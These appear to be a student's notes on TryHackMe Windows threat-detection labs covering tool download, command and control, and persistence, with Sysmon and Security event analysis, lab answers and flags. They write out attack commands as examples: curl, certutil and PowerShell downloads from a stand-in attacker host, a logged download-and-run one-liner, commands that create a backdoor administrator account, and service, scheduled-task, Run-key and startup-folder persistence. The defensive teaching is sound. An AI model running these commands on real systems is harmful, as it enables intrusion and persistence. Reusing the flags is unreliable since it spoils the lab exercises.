**Detecting Tool Transfer:** Detect tool transfer by tracking network connections and DNS queries from processes attempting to download external payloads.

![Event Viewer window showing a process tree of Ingress Tool Transfer via curl. First, CMD is launched, then the curl is started, then it connects to the malicious domain and puts a downloaded file in some folder.](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1749667313420.svg)

To complete this task, start from opening the URL **http://appsforfree.thm/trojan.exe** on the VM. Open the URL directly in the VM's browser, no additional tools need to be installed.

`curl.exe https://blackhat.thm/bad.exe -o good.exe`

This command represents another common native living-off-the-land (LotL) technique for **Ingress Tool Transfer**, using the native `curl.exe` client shipped with modern Windows builds to pull down a payload.**`curl.exe`:** A standard, built-in Windows command-line tool used to transfer data to and from a server using various network protocols (HTTP, HTTPS, FTP, etc.).**`[https://blackhat.thm/bad.exe](https://blackhat.thm/bad.exe)`:** The remote source URL hosting the malicious secondary payload or tool.**`o good.exe`:** The output option that saves the downloaded web file locally under the specified filename (`good.exe`), masking the original `bad.exe` binary name to evade basic filename-based detections.

`powershell -c "Invoke-WebRequest -Uri 'https://blackhat.thm/bad.exe' -OutFile 'good.exe'"`

This command illustrates the PowerShell-native method for **Ingress Tool Transfer**, executing an inline web request to retrieve a payload.**Command Breakdown `powershell`:** Launches the Windows PowerShell interpreter. **`c` / `Command`:** Executes the provided string parameter as a single PowerShell command and then terminates.**`Invoke-WebRequest`:** A built-in cmdlet (often aliased as `iwr`, `curl`, or `wget` inside PowerShell) used to fetch content from web endpoints.**`Uri '[https://blackhat.thm/bad.exe](https://blackhat.thm/bad.exe)'`:** Specifies the remote source URL hosting the malicious executable.**`OutFile 'good.exe'`:** Directs PowerShell to write the HTTP response body to disk as `good.exe`, masquerading the binary's original name (`bad.exe`).

**Answer the questions below**

> Open the Chrome browser on the VM and navigate to the URL. What is the flag in the response?
> 

THM{just_use_web_browser}

> Next, open CMD and download the file from the same URL using curl.exe. What is the flag in the response?
> 

THM{curl_is_cool}
run the query: C:\>curl.exe  [http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe) -o curl.txt, open the downloaded file. This command demonstrates a common native living-off-the-land (LotL) technique where an attacker uses a built-in Windows utility to perform **Ingress Tool Transfer**.

> Continue with the same CMD and URL, but now using certutil.exe. What is the flag in the response?
> 

THM{abusing_certutil}

 C:\>certutil.exe -urlcache -f [http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe) cert.txt

> Finally, download the same file using PowerShell IWR. What is the flag in the response?
> 

THM{power_of_powershell}

C:\>powershell -c "Invoke-WebRequest -Uri '[http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe)' -OutFile power.txt "   

# **Windows Threat Detection 3**

### Task 1 - Introduction

What if attackers aren't satisfied with just breaching the host but aim to stay, establish control, and use the system as a starting point for future operations?  

### Task 2 - Command and Control

**Command and Control:** Establishing continuous, remote command execution over an infected machine.

**Attacks Without C2:** Remote access without C2 is brief and easily lost, so attackers usually set up C2 immediately.

![An attacker breaching a server via RDP, accessing it as a normal user, and using GUI tools like Computer Management to view system information and continue the attack](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751662007366.png)

**Simplest C2**

For other Initial Access methods, threat actors can't simply use RDP every time they need to run a command, so they need some process that connects back to the attackers and waits for their commands 24/7. In the simplest case, the phishing attachment will be that process and establish the **Command and Control channel**, like on the [CobaltStrike C2(opens in new tab)](https://www.cobaltstrike.com/) screenshot below.

In more advanced cases, the attachment won't immediately connect back, but rather download an additional C2 malware, hide it in a folder like C:\Temp, and run it as a new stealthy process. This method is beneficial to keep the attack going if the victim decides to delete the original attachment. See how it worked in the [recent ransomware cases(opens in new tab)](https://umbrella.cisco.com/blog/cybersecurity-threat-spotlight-ransomware-trojans-loaders) and during the [APT29 phishing campaign(opens in new tab)](https://cloud.google.com/blog/topics/threat-intelligence/tracking-apt29-phishing-campaigns#:~:text=Mandiant%20also%20identified%20APT29%20utilizing).

![An attacker breaching a laptop via phishing attachment and launching C2 malware that connects back, granting remote system control](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751662007558.png)

For this task, access the attached VM and detect the C2 setup using Sysmon logs: **C:\Users\Administrator\Desktop\Practice\Task 2\Sysmon.evtx**

**Answer the questions below**

> Which suspicious archive did the user download?
> 

URGENT!.zip (filter event ID 15)

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%209.png)

User downloading a suspicious zip archive (`URGENT!.zip`) via Google Chrome into the Administrator's Downloads folder. Filenames using aggressive urgency (like `URGENT!`) are classic indicators of social engineering or phishing campaigns designed to trick users into executing malicious contents inside the archive.

> Where did the attackers hide the C2 malware file?
> 

C:\Users\Administrator\AppData\Roaming\update.exe

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2010.png)

This represents the execution phase following initial access: an adversary or dropper script used PowerShell to pull a secondary payload (`update.exe`) over HTTP from an internal/VPN IP (`10.14.97.15`), save it to a writeable user directory, and spawn it as a background process to establish persistence or a C2 channel.

- **(`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`):** The full file path of the executable that was run. In this case, it is standard 64-bit Windows PowerShell located in the default System32 directory.
- **Process ID (`3140`):** The unique numerical Process Identifier (PID) assigned by the Windows operating system to this specific running instance of PowerShell.

**Command Line Breakdown**
The highlighted `CommandLine` field shows PowerShell executing a single-line script via `iex` (`Invoke-Expression`):

1. **`$u="[http://10.14.97.15/update.exe](http://10.14.97.15/update.exe)"`**: Sets the source URL variable `$u` to retrieve a payload from an IP address.
2. **`$p="$env:APPDATA/update.exe"`**: Sets the local file path variable `$p` to target the current user's `AppData\Roaming` directory.
3. **`Invoke-WebRequest $u -OutFile $p`**: Downloads the payload binary from the attacker's server (`$u`) and writes it to disk (`$p`).
4. **`Start-Process $p`**: Immediately executes the newly downloaded binary (`update.exe`).

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2011.png)

**Process Image & PID:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (PID: `3140`). Notice that this is the **exact same process** that launched the payload download in the previous log.

- **Location:** `C:\Windows\System32\WindowsPowerShell\v1.0\` is the standard installation directory for PowerShell versions 1.0 through 5.1.
- **Architecture:** Executing `powershell.exe` from `System32` runs the native 64-bit version of PowerShell (on a 64-bit OS).
- **Note on `v1.0`:** The directory name remains `v1.0` for backwards compatibility reasons, even when running modern Windows PowerShell 5.1.

**Security Context**

- **LOLBIN (Living Off the Land Binary):** Security analysts monitor this path heavily because attackers frequently abuse built-in system tools like PowerShell to execute malicious scripts, download payloads, or establish C2 connections without needing to bring external tools onto the target host.

> What is the domain of the Command and Control server?
> 

route.m365officesync.workers.dev

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2012.png)

**Process Image (`C:\Users\Administrator\AppData\Roaming\update.exe`):** The exact file path on disk where the binary resides. The `AppData\Roaming` directory is a writeable user-space path frequently targeted by malware droppers to drop secondary payloads without requiring elevated administrative privileges.

**`QueryName: route.m365officesync.workers.dev`**This is the Domain Name System (DNS) query issued by the malware (`update.exe`). Threat actors designed this domain to look like a legitimate Microsoft Office 365 synchronization service (`m365officesync`) hosted on Cloudflare's serverless platform (`.workers.dev`). **9003** is the Windows DNS error code corresponding to `NXDOMAIN` (Non-Existent Domain).

`route.m365officesync.workers.dev`

- **`workers.dev`**: The public domain suffix provided by Cloudflare for its **Cloudflare Workers** serverless compute platform.
- **`m365officesync`**: The user-controlled Cloudflare subdomain name chosen by the project creator.
- **`route`**: The specific Worker script or route name deployed on that subdomain.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2013.png)

### Task 3 - Persistence Overview

**Persistence Overview:** Maintaining reliable, long-term access to a target system that survives reboots and credential updates.

![Threat actor breaches the victim via an unreliable channel that can be lost after an OS reboot or password changes and establishes an alternative, more reliable channel](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751396015493.svg)

**Persisting via RDP: M**any Windows breaches happen because of the exposed service: RDP with a weak password, a vulnerable mail server, or a misconfigured web app. For such scenarios, the threat actors can access the machine via the same exposed service over and over again until the vulnerability is fixed. Still, threat actors often deploy an additional Persistence method, for example:

- Create an additional hidden vulnerability in the breached service (e.g. a backdoor or a [web shell(opens in new tab)](https://attack.mitre.org/techniques/T1505/003/))
- Create a new user ([T1136(opens in new tab)](https://attack.mitre.org/techniques/T1136/)), make it an administrator ([T1098(opens in new tab)](https://attack.mitre.org/techniques/T1098/007/)), and use it for further RDP logins

Let's focus on the second method now and see how you or threat actors can manage users on Windows. The first option is to use the graphical utility by searching for "Computer Management" or by launching `lusrmgr.msc`. The second option is to use a command line, 

`lusrmgr.msc` is the Microsoft Management Console (MMC) snap-in for managing **Local Users and Groups** in Windows.

CMD and PowerShell Commands to Manage Users

```powershell
# 1. Two methods to create the "mr.backd00r" user
CMD C:\> net user "mr.backd00r" "p@ssw0rd!" /add
PS  C:\> New-LocalUser "mr.backd00r" -Password [...]

# 2. Two methods to add the user to Administrators
CMD C:\> net localgroup Administrators "mr.backd00r" /add
PS  C:\> Add-LocalGroupMember "Administrators" -Member "mr.backd00r"
```

**Detecting Backdoored Users:** Detecting backdoored users requires monitoring Security Event ID 4720 for all user creation events rather than relying solely on suspicious account names.

1. **Who** created the account? Can the person confirm the account creation?
2. **What** is the source IP and time of the creator's login? Is it expected?
3. **Which** other suspicious events can you see in the creator's session?

**Making Users Privileged:** Detecting backdoored users requires monitoring Security Event ID 4720 for all user creation events rather than relying solely on suspicious account names. ****The most commonly exploited groups are **Administrators** and **Remote Desktop Users**.

**Resetting Passwords:** Detecting hijacked accounts requires monitoring Security Event ID 4724 for unauthorized password resets on dormant local accounts.

![Screenshots and structure of 4720, 4732, and 4724 logs demonstrating that they share most of the fields like the source and target user](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751312029910.svg)

For this task, try to detect a persistence via the backdoored user account: **C:\Users\Administrator\Desktop\Practice\Task 3\Security.evtx**

**Answer the questions below**

> How many times did the threat actor fail to log in to the Administrator?
> 

6 (event ID 4625)

> After the successful login, which backdoor user did the attacker create?
> 

support (4720)

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2014.png)

This Windows Security Event ID 4720 (A user account was created) log captures the creation of a local user account on the target system.

Subject (The Creator): The creation command was executed under the active session of the built-in `Administrator` account. New Account (The Created Profile): A local user named `support` was generated. **Attributes** section lists the specific configuration properties assigned to a user account at the moment it is created or updated. **SAM Account Name:** The logon name used for backward compatibility with older Windows versions (e.g., `support`).

> Which privileged group was the backdoor user added to?
> 

Administrators (4732)

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2015.png)

Subject (Who Performed the Action): Executed within the same logon session as the initial account creation seen in Event 4720(A member was added to a security-enabled local group). Member (Who Was Added): The newly created local account `support` is being assigned group rights. Group (Target Group): The account was added to the standard Windows local `Users` group.

### Task 4 - Persistence: Tasks and Services

**Malware Persistence: Malware achieves reboot-resistant persistence on non-RDP targets by using automated startup mechanisms to keep C2 connections active.**

**Services and Tasks**

| **Persistence Method** | **Attack Example** | **Event ID Logging** |
| --- | --- | --- |
| Create a Windows Service
(Runs after OS startup) | `sc create "BadService" binpath= "C:\malware.exe" start= auto` | **Launch of sc.exe:** Sysmon / **1**
**Service creation:** Security / **4697** |
| Create a Scheduled Task
(Run after OS startup) | `schtasks /create /tn "BadTask" /tr "C:\malware.exe" /sc onstart /ru System` | **Launch of schtasks.exe:** Sysmon / **1**
**Scheduled task creation:** Security / **4698** |

**Detecting Services:** Attackers abuse Windows services via `sc.exe` to automatically run malware on system startup for persistent C2 access. In logs, you can detect malicious services in three ways:

1. Detect the launch of the `sc.exe create` command via Sysmon event ID **1**
2. Detect service creation via Security event ID **4697** or System event ID [7045(opens in new tab)](https://www.manageengine.com/products/active-directory-audit/kb/system-events/event-id-7045.html)
3. Detect suspicious processes with a `services.exe` parent process

![Three panels showing event ID 4697 fields, process tree of the service persistence, and service appearance in "Services"](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1752777822153.svg)

**Detecting Tasks:** Attackers favor Scheduled Tasks via `schtasks.exe` for malware persistence because they are easy to configure, flexible, and simple to hide among legitimate OS tasks. You can detect scheduled tasks in three ways:

1. Detect the launch of the `schtasks.exe /create` command via Sysmon event ID **1**
2. Detect and analyze scheduled task creation events via Security event ID **4698**
3. Detect suspicious processes with a `svchost.exe [...] -s Schedule` parent

![Three panels showing event ID 4698 fields, process tree of the scheduled task persistence, and task appearance in "Task Scheduler"](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1752777823066.svg)

The attackers left two backdoors and restarted the system.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2016.png)

**Event Type:** Security Event ID 4798 ("A user's local group membership was enumerated"). Subject (Who Performed the Action): The action was initiated by the local `Administrator` account session. User (Target User Inspected): The account whose local group memberships were checked. Process Information (Tool Used): The execution was triggered via the Microsoft Management Console (MMC GUI tool), likely `lusrmgr.msc` or `compmgmt.msc`.

**Backdoor #1: Local Account Persistence**

- **What to look for:** A newly created local user account added to privileged groups.
- **Key Event IDs:**
    - **4720:** Tracks when the rogue user (e.g., `support`) was initially created.
    - **4732:** Tracks when that account was added to critical local groups like `Administrators` or `Remote Desktop Users` to grant RDP access.
    - *(Alternative)* **4724:** Tracks if the attacker reset the password of an existing, dormant account instead of creating a new one.

**2. Backdoor #2: Automated Malware Persistence (Non-RDP)**

- **What to look for:** A mechanism configured to launch malicious code automatically upon system boot.
- **Key Event IDs & Artifacts:**
    - **4697** *(or System Event ID 7045)*: Logs the creation of a new Windows **Service** (`sc.exe`). Services automatically run malicious binaries in the background when the OS starts up.
    - **4698**: Logs the creation of a new **Scheduled Task** (`schtasks.exe` or `taskschd.msc`) set to trigger on system startup or user logon.

**3. The System Reboot**

- **What to look for:** Confirmation of the reboot event in the **System Log**.
- **Key Event IDs:**
    - **1074:** Logs system shutdown or restart events (identifying the process or user that initiated the reboot).
    - **6005 / 6006:** Logs when the Event Log service starts (system boot) and stops (system shutdown).

Can you uncover them all using Security and Sysmon logs? **C:\Users\Administrator\Desktop\Practice\Task 4\**

**Answer the questions below**

> Which Windows service was created to persist the Nessie malware?
> 

Data Protection Service

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2017.png)

> Which scheduled task was created to persist the Troy malware?
> 

AmazonSync (event ID 4698)

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2018.png)

**Event ID 4698**, which explicitly logs the creation of a new **Scheduled Task** on the machine (`THM-DFIR-VM-3`).

- **Executable Payload (`<Command>`):** `C:\Program Files\Common Files\troy.exe`
    - *Analysis:* The scheduled task is configured to execute `troy.exe`. This is the second backdoor binary set up for persistence.
- **Privilege Scope (`<UserId>`):** `S-1-5-18`
    - *Analysis:* `S-1-5-18` is the Security Identifier (SID) for the **LOCAL SYSTEM** account (`NT AUTHORITY\SYSTEM`). The task runs with full local administrative privileges.

> What flag do you get after finding and running the Troy malware?
> 

THM{c2_is_on_schedule!}

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2019.png)

**Sysmon Event ID 1 (Process Creation)**, proving that the scheduled task created earlier actually executed post-reboot. 

- **Child Process (`CommandLine`):** `"C:\Program Files\Common Files\troy.exe" -d`
    - *Analysis:* `troy.exe` is launched with a flag (`d`, likely for daemon/detached mode).
- **Execution Context (`User` / `IntegrityLevel`):** `NT AUTHORITY\SYSTEM` / `System`
    - *Analysis:* The process is running with maximum local privileges, matching the Scheduled Task configuration.
- **Parent Process (`ParentImage` & `ParentCommandLine`):**
    - **ParentImage:** `C:\Windows\System32\svchost.exe`
    - **ParentCommandLine:** `C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule`
    - *Analysis:* The parent process is the Task Scheduler service (`svchost.exe` hosting `Schedule`). This confirms the execution was triggered directly by the scheduled task service rather than a manual command prompt or user logon.

This event confirms successful persistence execution. After the system rebooted, the Windows Task Scheduler automatically spawned `troy.exe` under elevated `SYSTEM` privileges to restore the attacker's secondary foothold.

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2020.png)

### Task 5 - Persistence: Run Keys and Startup

**Run Keys and Startupz**

| **Persistence Method** | **Attack Example** | **Event ID Logging** |
| --- | --- | --- |
| Add malware to Startup Folder
(Runs upon user login) | `copy C:\malware.exe
"%AppData%\Microsoft\Windows\Start Menu\Programs\Startup\malware.exe"` | **New startup item:** Sysmon Event ID **11** |
| Add malware to "Run" keys
(Runs upon user login) | `reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
/v BadKey /t REG_SZ /d "C:\malware.exe"` | **New registry value:** Sysmon Event ID **13** |

**Detecting Startup:** The Startup folder provides an easy, path-accessible way to automatically run applications or shortcuts upon user login. 

```
C:\Users\<USER>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\
Or for all users: C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp
```

Because the Startup folder is typically empty, attackers use it for persistence, detectable via Sysmon Event ID 11 despite binaries spawning under `explorer.exe`.

![Three panels showing event ID 11 fields, process tree of the startup persistence, and malware appearance in the Startup folder](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751656467842.svg)

**Detecting Run Keys:** Run key persistence works similarly to the Startup folder, but requires adding an executable path as a new value within the Windows Registry.

```
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
Or for all users: HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run
```

To view the "Run" entries, you can launch the `regedit.exe` or search for "Registry Editor" and go to the path shown above. To detect the malicious entry from logs, you can monitor registry change events (Sysmon Event ID **13**) affecting the Run keys:

![Three panels showing event ID 13 fields, process tree of the run key persistence, and malware appearance in registry Run key](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751656467821.svg)

Use all the tools you know to uncover the newly learned backdoors!

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2021.png)

This screenshot displays a **Sysmon Event ID 11 (File Create)** log capture, providing forensic proof of Startup folder persistence being established on the endpoint. 

- **Rule Name (`RuleName`):** `T1023`
    - *Analysis:* Matches MITRE ATT&CK technique mapping for shortcut/startup modification.
- **Executing Process (`Image` & `ProcessId`):** `C:\Windows\system32\cmd.exe` (PID `3192`)
    - *Analysis:* A Command Prompt window was used to place or output the file into the Startup directory.
- **Target File (`TargetFilename`):** `C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\odin.cmd`
    - *Analysis:* A malicious script/batch file (`odin.cmd`) was written directly into the local `Administrator` account's **Startup** folder.
- **User Context (`User`):** `THM-DFIR-VM-3\Administrator`
    - *Analysis:* The operation was carried out under the elevated `Administrator` account.

This log captures an attacker establishing **Startup Folder Persistence**. Any binary or script dropped into this specific directory (in this case, `odin.cmd`) will automatically execute under `explorer.exe` whenever the `Administrator` user logs into the system.

**C:\Users\Administrator\Desktop\Practice\Task 5\**

**Answer the questions below**

> What is the parent process image of the "Odin" malware?
> 

C:\Windows\explorer.exe

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2022.png)

**Executed Binary (`Image` & `CommandLine`):** `C:\Users\Public\kitten.exe -d`

- *Analysis:* Executing from `C:\Users\Public\`, a common world-writable directory targeted by attackers to drop staging payloads.

**Parent Process (`ParentImage` & `ParentCommandLine`):**

- **ParentImage:** `C:\Windows\explorer.exe`
- **ParentCommandLine:** `C:\Windows\Explorer.EXE`
- *Analysis:* `explorer.exe` as the parent confirms this binary was triggered via the **Startup Folder** mechanism (or a GUI double-click) during user desktop shell initialization, rather than via a service or command-line script.

This event confirms that a startup payload (`kitten.exe`) successfully executed upon system logon, validating another active persistence layer established on the system.

> What is the last line that the "Odin" malware outputs?
> 

Done doing bad stuff!

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2023.png)

This **Sysmon Event ID 1 (Process Creation)** log captures the exact moment the malicious script stored in the Startup folder was executed by Windows upon logon.

**Executed Process (`Image`):** `C:\Windows\System32\cmd.exe` (PID `5352`)

- *Analysis:* Windows invoked the command processor to interpret and execute the script stored in the Startup directory.
- **Command Line (`CommandLine`):** `C:\Windows\system32\cmd.exe /c ""C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\odin.cmd""`
    - *Analysis:* The `/c` switch tells `cmd.exe` to run the specified command string (in this case, executing `odin.cmd`) and then terminate. This links directly back to the `odin.cmd` file creation seen in the earlier Event ID 11 log.
- **User Context (`User` & `IntegrityLevel`):** `THM-DFIR-VM-3\Administrator` / `High`
    - *Analysis:* Executed with full administrative rights upon logon.
    
    **Drop Phase (Event 11):** `cmd.exe` created `odin.cmd` in the Startup folder.
    
    **Execution Phase (Event 1):** Upon system login/reboot, Windows automatically invoked `cmd.exe` to run `odin.cmd`, which likely staged secondary payloads like `kitten.exe`.
    

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2024.png)

This **Sysmon Event ID 1 (Process Creation)** log records a PowerShell process executing inline commands. In the context of the overall investigation, this shows post-exploitation or simulation activity triggered after the initial persistent backdoors established their hold.

- **Executed Image (`Image` & `ProcessId`):** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (PID `5396`)
    - *Analysis:* The native 64-bit PowerShell engine was invoked.
- **Command Line (`CommandLine`):**`powershell -Command "Write-Output 'Doing bad stuff...'; for ($i = 0; $i -lt 10; $i++) { $line = -join (1..10 | ForEach-Object { Get-Random -Minimum 0 -Maximum 2 }); Start-Sleep -Milliseconds 150; Write-Output $line }; Write-Output 'Done doing bad stuff!'; Start-Sleep -Milliseconds 150"`
    - *Analysis:* The process runs an inline string command (`Command`). The script prints starting/ending banners ("Doing bad stuff...") and iterates through a 10-cycle `for` loop, generating random binary strings (0s and 1s) with simulated delays.
- **Security Context (`User` & `IntegrityLevel`):** `THM-DFIR-VM-3\Administrator` / `High`
    - *Analysis:* Executed under elevated administrative privileges.

**Logon Trigger:** User authenticates $\rightarrow$ explorer.exe launches odin.cmd from the Startup folder. **Payload Execution:** odin.cmd invokes powershell.exe with this scripted block to execute post-exploitation instructions (or lab activity telemetry).

What flag do you get after finding and running the "Kitten" malware?

THM{persisting_in_basket!}

 go to kitten.exe direction 

![image.png](SOC%20L1%20-%209%20Windows%20Threat%20Detection%201-2-3/image%2025.png)

### Task 6 - Impact and Threat Detection Recap

**Need for Persistence:** Threat actors require persistence to maintain long-term access, survive reboots, and ensure continuous operation without having to re-infect the target system.

1. **Add the host to a botnet and use it for further attacks**
    - Like how the Kraken Botnet [combines(opens in new tab)](https://www.zerofox.com/intelligence/meet-kraken-a-new-golang-botnet-in-development/#details) crypto miner, data stealer, and C2 capabilities
2. **Spy on the victim as a part of a state-sponsored campaign**
    - Like how Volt Typhoon [stayed undetected(opens in new tab)](https://www.itpro.com/security/cyber-attacks/volt-typhoon-threat-group-electric-grid) in the US electric grid for nearly a year
3. **Use the victim as an entry point to the network, breaching which could take months**
    - Like in [the case(opens in new tab)](https://thedfirreport.com/2024/04/29/from-icedid-to-dagon-locker-ransomware-in-29-days/#timeline) where threat actors spent 29 days breaching a full network

**Active Directory and Ransomware:** Active Directory is the primary target for ransomware attacks because compromising it allows attackers to halt entire enterprise operations through domain-wide encryption and data theft.

![A ransom note printed on the McLaren hospitals' printers informing the victim that the data is stolen](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751659615856.png)

**Threat Detection Recap:** Every complex ransomware outbreak begins with a single system breach, making early detection at the initial access or persistence stage critical to preventing domain-wide compromise. 

![MITRE matrix showing how the acquired knowledge is mapped to MITRE techniques](https://cdn-images.tryhackme.com/user-uploads/678ecc92c80aa206339f0f23/room-content/678ecc92c80aa206339f0f23-1751412888401.png)

**Answer the questions below**

> What is the biggest threat to most corporate Windows networks?
> 

Ransomware

> At which stage is it best to detect and stop the attack (e.g. Exfiltration)?
> 

Initial Access

### Task 7 - Conclusion

In this room, you explored Command and Control, Persistence, and Impact - three tactics observed during advanced attack campaigns. You learned why attackers establish C2 channels, how they maintain long-term access using scheduled tasks, startup folders, services, and run keys, and how to detect these actions through Windows event logs.

 **Sysmon Event ID s**

| **Event ID** | **Event Name** | **Why It's Critical** | **Primary Use Case** |
| --- | --- | --- | --- |
| **1** | **Process Creation** | Most vital Sysmon event. Captures process execution, command-line arguments, parent processes, and file hashes. | Detecting malicious command execution, LOLBins usage, and process spoofing. |
| **3** | **Network Connection** | Logs TCP/UDP connections initiated by processes, including source/destination IP, port, and user. | Uncovering Command & Control (C2) communication, data exfiltration, and lateral movement. |
| **7** | **Image Loaded** | Logs when a process loads a DLL or driver module. | Spotting DLL side-loading, DLL injection, and unauthorized driver loading. |
| **8** | **CreateRemoteThread** | Logs when a process creates a thread in another process space. | High-fidelity detection for process injection (e.g., Cobalt Strike, Mimikatz). |
| **10** | **ProcessAccess** | Tracks when a process opens a handle to another process. | Detecting LSASS memory dumping (credential harvesting) or process tampering. |
| **11** | **FileCreate** | Logs when a file is created or overwritten. | Monitoring ransomware dropping binaries, staging files, or web shell creation. |
| **12 / 13 / 14** | **Registry Operations** | Tracks Registry object creation, deletion, and value modifications. | Catching persistence mechanisms (Run keys, Startup folders, services modification). |
| **22** | **DNSEvent** | Captures DNS queries made by applications, including the resolved IP address. | Identifying connections to newly registered domains or DNS tunneling. |

**Windows Event ID s**

| **Event ID** | **Log Type** | **Event Name** | **Why It's Critical** | **Primary Use Case** |
| --- | --- | --- | --- | --- |
| **4624** | Security | An account was successfully logged on | Core baseline for user activity. Logs logon type (Interactive, Network, RDP). | Tracking user activity, detecting unauthorized remote access (RDP/SMB). |
| **4625** | Security | An account failed to log on | Essential for spotting brute-force attacks and password spraying. | Alerting on brute-force attempts and account lockout conditions. |
| **4672** | Security | Special privileges assigned to new logon | Indicates an admin-level user or elevated service logged on. | Detecting administrative access, privilege escalation, and lateral movement. |
| **4688** | Security | A new process has been created | Native Windows equivalent to Sysmon ID 1 (requires command-line auditing policy enabled). | Detecting malicious binary execution and LOLBins usage. |
| **4720** | Security | A user account was created | High-fidelity persistence indicator. | Spotting attacker-created backdoor user accounts. |
| **4728 / 4732 / 4756** | Security | Member added to security group | Fires when a user is added to critical groups (e.g., Domain Admins, Administrators). | Privilege escalation and unauthorized domain control attempts. |
| **7045** | System | A service was installed in the system | Tracks newly registered Windows services. | Detecting persistence mechanisms, malicious service deployment, and PSEXEC/Cobalt Strike. |
| **1102** | Security | The audit log was cleared | High-severity security alert. | Detecting anti-forensics efforts and attackers covering their tracks. |
| **4657** | Security | A registry value was modified | Monitors sensitive registry hives when auditing is enabled. | Spotting startup persistence, security control tampering, or UAC bypasses. |
| **4104** | PowerShell | Script Block Logging | Captures full, un-obfuscated execution of PowerShell scripts. | Uncovering obfuscated malware payloads, fileless attacks, and administrative abuse. |

**Logon type of the event**

**#2 – Interactive:** Local logon through the Windows login screen.

**#3 – Network:** A user or computer has logged onto a computer through the network, occurs when accessing network resources.

**#4 – Batch:** A batch process or server has logged on a user.

**#5 – Service:** A service has been started by the Service Control Manager.

**#7 – Unlock:** A user has unlocked their workstation.

**#8 – NetworkCleartext:** A user has logged on through the network, but their credentials were transferred in clear text. This logon type should not occur.

**#9 – NewCredentials:** Occurs when the command RunAs is used with the parameter /netonly. This means the application itself is launched by the locally signed in user, but new credentials are used when signing into the network.

**#10 – RemoteInteractive:** A user has logged onto a computer using the Remote Desktop Protocol. Distinguishes remote access from local interactive logons.

**#11 – CachedInteractive:** A user has logged onto a computer, but the domain controller is not available to authenticate the user – for example, when an employee uses their work laptop at home. In this event, Windows compares their credential hash to the hashes of their last successful logins on the device to authenticate the user.